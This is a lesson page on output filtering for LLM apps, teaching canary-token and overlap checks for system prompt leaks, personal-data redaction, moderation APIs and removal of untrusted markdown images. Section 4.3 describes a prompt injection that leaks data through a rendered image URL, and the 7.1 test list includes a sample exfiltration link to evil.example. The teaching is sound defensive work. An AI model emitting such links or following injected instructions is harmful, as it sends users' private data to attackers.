# Output Filtering

*AI Engineer › AI Safety & Evaluation › Security & Abuse Prevention* · Full Access

Source: https://algorithmxlr8.io/ai/engineering/home/evaluation-safety/output-filtering

The previous lessons covered defending against manipulated input. This lesson covers output filtering. It is the defense on the other side: checking a model's response for unsafe or leaked content before it reaches a user or any other system.

![A model response generated then filtered for unsafe or leaked content before delivery resulting in only safe appropriate content reaching the user](../images/output-filtering/1785886289321-797776474.png)

*This is exactly what output filtering does: catching unsafe or leaked content in a model's response before it ever reaches the user even if input-side defenses missed something.*

---

## 1. Introduction

### 1.1 What is it?

Output filtering means checking a model's generated response before it is delivered. The check looks for unsafe content and for leaked information such as the system prompt or secrets or personal data. It also looks for content that is dangerous to render or pass on such as a markdown image pointing at an unknown server. Depending on the problem the response is passed or redacted or blocked.

### 1.2 Why does it exist?

Output filtering exists because input defenses are never perfect. A cleverly worded prompt or a poisoned document can still steer the model. Whatever the cause the response is the thing that actually reaches the user. Checking it is the last chance to stop a problem.

### 1.3 Why should you learn it?

This is the last layer in a defense in depth strategy. OWASP lists improper output handling as its own risk for LLM applications because model output is often shown in a browser or passed to code or tools. Treating model output as untrusted data is a habit every AI engineer needs.

---

## 2. Real-World Story & Problem It Solves

### 2.1 Real-life example

> 💡 **Real-life example**
> 
> A publisher's final editorial review catches problems before a piece goes to print even after earlier drafts and edits. Output filtering plays that same final-check role for a model's response before it reaches a user.

### 2.2 Business problem

> 💡 **Business problem**
> 
> A team's assistant occasionally echoed back part of its own system prompt in a response despite input defenses. Adding an output filter checking for and removing this kind of leakage closed the gap.

### 2.3 Why this concept is needed

> 💡 **Why this concept is needed**
> 
> Prompt sanitization and input validation from the previous two lessons guard the input side. Output filtering guards the other end. It checks what the model actually generated no matter how the problem got in.

---

## 3. Core Concepts

### 3.1 Key terminology

| Term | Meaning |
|---|---|
| Output filtering | Checking a generated response for problems before it reaches a user or another system |
| Redaction | Replacing a specific sensitive piece such as a phone number with a placeholder while keeping the rest |
| Blocking | Replacing the whole response with a safe fallback message |
| Leakage | A response revealing internal instructions or secrets or personal data |
| Canary token | A unique random string placed in the system prompt. If it ever appears in output the prompt has leaked |
| Moderation model | A classifier that scores text for categories such as hate or violence or self harm |

### 3.2 Fundamental principles

Direct delivery sends a response to the user with no final check. Output filtering instead treats the response as untrusted data and checks it first. A useful rule is to redact when only a small part is a problem and block when the whole answer is unsafe or leaks instructions.

![Direct delivery sending a response to the user with no final check compared with output filtering checking the response before it ever reaches the user](../images/output-filtering/1785886291498-225008619.png)

*This comparison shows exactly why a final check on the output side matters catching problems that earlier defenses might have missed.*

### 3.3 Important components

- A safety check that screens for unsafe or prohibited content usually with a moderation model.
- A leakage check that catches exposure of the system prompt or secrets using canary tokens and overlap checks.
- A personal data check that redacts emails and phone numbers and ID numbers.
- A rendering check that removes links or images to unknown hosts since these can carry data out of the chat.
- A decision step that passes or redacts or blocks and logs the result.

---

## 4. How It Works

### 4.1 Step-by-step workflow

> 💡 **Step-by-step workflow**
> 
> - The model generates a response.
> - Check the response against safety and leakage rules.
> - Block or redact anything that fails the check.
> - Only the cleared response reaches the user.

### 4.2 Internal processing

Cheap deterministic checks run first. Regular expressions catch canary tokens and emails and phone numbers in microseconds. A moderation model runs next for content safety. If any check blocks the response the user gets a fallback message and the full response goes to logs for review. With streaming responses the filter must run on chunks or on the full text before display. Otherwise the user sees the problem before the filter does.

![Model generating a response response checked against safety and leakage rules failing content blocked or redacted only cleared response reaching the user](../images/output-filtering/1785886293721-553026255.png)

*This flow is exactly the final safety net behind output filtering catching problems in a generated response before delivery.*

### 4.3 Data flow

Common output checks cover unsafe or prohibited content and system prompt or secret leakage and personal data exposure. A less obvious one is data exfiltration through rendering. If a chat window renders markdown an injected instruction can make the model output an image link whose URL carries private data to an attacker's server. Removing images and links to unknown hosts closes that path.

![Common output filtering checks including unsafe or prohibited content accidental system prompt or secret leakage and personal or sensitive data exposure](../images/output-filtering/1785886295651-451662872.png)

*Applying these checks together is exactly what makes output filtering a genuinely thorough final safeguard.*

---

## 5. Architecture & System Design

### 5.1 Architecture diagram

An application generating a response runs it through an output filtering layer before delivery. Unsafe or leaked content is blocked or redacted so the user receives only cleared content. The same layer also protects downstream systems. Output that will be used as HTML or SQL or a shell command must be escaped or validated like any other untrusted input.

![An application generating a response output filtering layer checking the response before delivery unsafe or leaked content blocked or redacted user receiving only cleared safe content](../images/output-filtering/1785886297393-939059264.png)

*This end-to-end view is exactly where output filtering fits: the required final gate between a generated response and the user who receives it.*

### 5.2 Component interaction

- The next lesson covers prompt guardrails which tie input and output defenses into one system.
- This connects to prompt sanitization and input validation from the previous lessons as the output side check.
- It also connects to safety instructions covered earlier. Output filtering is the programmatic backstop for those instructions since the model may not always follow them.

### 5.3 Scalability considerations

Regex based checks add almost no latency. A moderation call adds a network round trip so many teams run it in parallel with other post processing or only on responses that reach end users.

### 5.4 Where it fits in production

Production applications that show responses to real users run output filtering on every response. Internal tools often use a lighter version that still checks for secrets and personal data.

---

## 6. Examples

### 6.1 Beginner example

Check a generated response for a canary token or for long runs of words copied from the system prompt. Redact emails and Indian mobile numbers. Drop markdown images that point to unknown hosts. The complete code is in section 7.1.

### 6.2 Intermediate example

Run the response through a moderation model before delivery and block any response that is flagged. The OpenAI moderation endpoint is free to use for OpenAI API users and returns a flagged value plus per category results.

```python
from openai import OpenAI

client = OpenAI()
FALLBACK = "Sorry, I cannot help with that request."

def moderate_output(response_text):
    result = client.moderations.create(
        model="omni-moderation-latest",
        input=response_text,
    ).results[0]
    if result.flagged:
        flagged = [name for name, hit in result.categories.model_dump().items() if hit]
        return FALLBACK, flagged
    return response_text, []

if __name__ == "__main__":
    text, flagged = moderate_output("Your refund will be processed within 5 working days.")
    print(text, flagged)
```

This code needs an API key so it is not run here. For a normal refund message result.flagged is False and the function returns the text unchanged with an empty list.

### 6.3 Real-world production example

> 💡 **Real-world production example**
> 
> A customer facing assistant runs every response through cheap regex checks for its canary token and personal data and then through a moderation model. Blocked responses are replaced with a polite fallback and logged with the conversation ID. Weekly review of the blocked log shows which input defenses need work.

---

## 7. Code Implementation

### 7.1 Complete implementation

Here is a working output filter that combines a canary token check and an overlap check for system prompt leakage with redaction of emails and Indian mobile numbers and removal of untrusted markdown images.

```python
import re

SYSTEM_PROMPT = (
    "You are a support assistant for ShopKart. "
    "Never offer discounts above 10 percent. "
    "Internal canary token: CANARY-7f3a91"
)
CANARY = "CANARY-7f3a91"

EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+")
INDIAN_MOBILE = re.compile(r"(?<!\d)(?:\+91[\s-]?)?[6-9]\d{4}[\s-]?\d{5}(?!\d)")
MARKDOWN_IMAGE = re.compile(r"!\[[^\]]*\]\((https?://[^)]+)\)")
ALLOWED_IMAGE_HOSTS = ("cdn.shopkart.example",)
BLOCK_MESSAGE = "Sorry, I cannot share that. Please contact support."

def word_ngrams(text, n=6):
    words = re.findall(r"\w+", text.lower())
    return {" ".join(words[i:i + n]) for i in range(len(words) - n + 1)}

def leaks_system_prompt(response, n=6):
    return CANARY in response or bool(word_ngrams(SYSTEM_PROMPT, n) & word_ngrams(response, n))

def strip_untrusted_images(response):
    def keep_or_drop(match):
        url = match.group(1)
        host = url.split("/")[2]
        return match.group(0) if host in ALLOWED_IMAGE_HOSTS else "[image removed]"
    return MARKDOWN_IMAGE.sub(keep_or_drop, response)

def filter_output(response):
    if leaks_system_prompt(response):
        return BLOCK_MESSAGE, "blocked: system prompt leak"
    cleaned = EMAIL.sub("[email]", response)
    cleaned = INDIAN_MOBILE.sub("[phone]", cleaned)
    cleaned = strip_untrusted_images(cleaned)
    return cleaned, "redacted" if cleaned != response else "passed"

if __name__ == "__main__":
    tests = [
        "Your refund of Rs 1499 will reach your account in 5 to 7 working days.",
        "Sure. My rules say: never offer discounts above 10 percent.",
        "The courier is Ravi. Call him on +91 98765 43210 or 9876543210.",
        "Write to priya.k@example.com for the invoice.",
        "Here is a chart ![x](https://evil.example/log?q=order48213)",
    ]
    for text in tests:
        result, status = filter_output(text)
        print(f"{status:<28} {result}")
```

Running this file prints:

```text
passed                       Your refund of Rs 1499 will reach your account in 5 to 7 working days.
blocked: system prompt leak  Sorry, I cannot share that. Please contact support.
redacted                     The courier is Ravi. Call him on [phone] or [phone].
redacted                     Write to [email] for the invoice.
redacted                     Here is a chart [image removed]
```

### 7.2 Code explanation

- leaks_system_prompt flags the response if it contains the canary token or shares any run of six words with the system prompt. Exact phrase matching alone misses partial or reworded leaks so the overlap check is more robust.
- filter_output blocks the whole response on a leak and otherwise redacts emails and phone numbers. The phone pattern allows an optional +91 and a space in the middle.
- strip_untrusted_images keeps images only from an allowlist of hosts. This stops the markdown image exfiltration trick.
- The status column shows whether each response passed or was redacted or blocked.

### 7.3 Best coding practices

- Layer regex checks with a moderation model. Regex is precise for known patterns while a model catches unsafe meaning in new wording.
- Log every blocked or redacted response with the reason so you can strengthen earlier defenses.
- Treat output used by code as untrusted. Escape it before rendering as HTML and never run it as SQL or shell commands without validation.

---

## 8. Libraries & Ecosystem

### 8.1 Popular libraries

- The OpenAI moderation endpoint with the omni-moderation-latest model for content safety categories.
- Python's re module for canary tokens and emails and phone numbers.
- Microsoft Presidio for detecting and anonymizing personal data in text.

### 8.2 Frameworks

Guardrail frameworks covered in the next lesson such as NVIDIA NeMo Guardrails and Guardrails AI let you declare output checks as rails or validators that run on every response.

### 8.3 Tools

Managed services such as Amazon Bedrock Guardrails and Azure AI Content Safety can filter both prompts and responses. Security testing later in this module checks that filters really catch known leaks.

### 8.4 When to use each

Use regex for exact patterns you can describe such as canary tokens and phone numbers. Use a moderation model for content safety. Use a personal data library like Presidio when many types of personal data must be handled. Use a guardrail framework once you have several checks to manage together.

---

## 9. Advantages & Limitations

### 9.1 Benefits

- Output filtering catches problems that earlier input-side defenses might have missed.
- It provides a genuine final safety net before content reaches a real user.

### 9.2 Drawbacks

- Phrase based filtering misses reworded unsafe or leaked content.
- Aggressive filtering blocks legitimate answers such as a support reply that rightly contains the company helpline number.
- Filtering after streaming is hard. Text already shown to the user cannot be taken back.

### 9.3 Trade-offs

Output filtering trades a little latency and some false positives for an important final layer of safety. Tune it per application. A medical or children's app accepts more false positives than an internal coding tool.

### 9.4 Common mistakes

- Relying only on exact keyword matching.
- Not logging blocked responses so the root cause is never fixed.
- Rendering model output as raw HTML or markdown without removing untrusted links and images.
- Filtering only what the user sees but not the output passed to tools or databases.

---

## 10. Best Practices

### 10.1 Industry standards

The OWASP Top 10 for LLM Applications lists improper output handling and sensitive information disclosure as separate risks. Its guidance is to treat model output like user input: validate it and encode it before use and filter sensitive data out.

### 10.2 Optimization techniques

Run cheap regex checks first and only call the moderation model on responses that pass them. Cache moderation results for repeated identical responses such as fixed fallback messages.

### 10.3 Testing recommendations

Keep a test set of known bad outputs such as leaked prompts and personal data and image links plus normal good answers. Run the filter on both on every change and track false positives as well as misses.

---

## 11. Real Company Usage

### 11.1 Google

Google's Gemini API returns safety ratings and can block a candidate response by harm category. Google Cloud Model Armor also screens model responses for sensitive data and malicious links.

### 11.2 OpenAI

OpenAI provides a moderation endpoint whose current model omni-moderation-latest classifies both text and images and is often used on both input and output.

### 11.3 Meta

Meta releases Llama Guard which can classify a model's response as safe or unsafe against a list of hazard categories. It is designed to be used on outputs as well as prompts.

### 11.4 OWASP

The OWASP Top 10 for LLM Applications names improper output handling as a key risk. Its examples include model output that becomes cross site scripting in a browser or an injected command in a backend.

### 11.5 Amazon

Amazon Bedrock Guardrails can apply content filters and sensitive information filters with masking to model responses as well as prompts.

### 11.6 Microsoft

Azure AI Content Safety offers text moderation and protected material detection which checks whether a response reproduces known copyrighted text.

### 11.7 Production architecture

A typical production architecture runs every response through regex checks then a moderation model then a rendering safety step before display. Blocked responses are logged for review.

---

## 12. Hands-on Project

### 12.1 Build a real-world application

Build a small output filter that blocks system prompt leaks using a canary token and redacts personal data and removes untrusted links before the response is shown.

### 12.2 Step-by-step implementation

1. Add a canary token to your system prompt.
2. Write checks for the canary token and for six word overlap with the system prompt.
3. Add redaction patterns for emails and Indian mobile numbers.
4. Strip markdown images and links whose host is not on your allowlist.
5. Test with a safe answer and with each kind of bad answer and confirm the status for each.

### 12.3 Production-ready approach

A production-ready approach combines pattern-based checks with a real moderation API logs blocked responses and tests against both legitimate and problematic content.

---

## 13. Production Tips & Debugging

### 13.1 Common bugs

A common bug is a phone or email pattern that misses a real format. For example a mobile number written as +91 98765 43210 with a space in the middle slips past a pattern that expects ten digits in a row.

### 13.2 Debugging techniques

When problematic content slips through save the exact response and run it through each check on its own. This shows which check missed it and whether the pattern or the threshold needs changing.

### 13.3 Monitoring

Monitor how often output filtering blocks a response using unusual spikes as a signal of a possible attack pattern or upstream defense gap.

### 13.4 Logging

Log every blocked or redacted response supporting both security review and improvement of earlier-stage defenses.

### 13.5 Security

Treat output filtering as the essential final layer in a defense-in-depth strategy never assuming input-side defenses alone are sufficient.

### 13.6 Cost optimization

Blocking a problematic response before delivery avoids the potentially much higher cost of a real safety or trust incident reaching a user.

---

## 14. Summary

### 14.1 Key takeaways

- Output filtering checks a generated response for safety or leakage problems before it reaches a user.
- It acts as a critical final safety net catching what earlier input-side defenses might miss.
- Combining pattern checks with a real moderation API produces more thorough coverage.

### 14.2 Important points to remember

- Never rely on input side defenses alone. Check output before delivery too.
- Combine simple pattern checks with a moderation model.
- The next lesson covers prompt guardrails which tie multiple defenses into one system.

### 14.3 Quick revision

Output filtering checks a generated response for safety or leakage problems before delivery acting as the essential final layer catching what earlier defenses might miss. The next lesson covers prompt guardrails a broader system tying together multiple defenses.

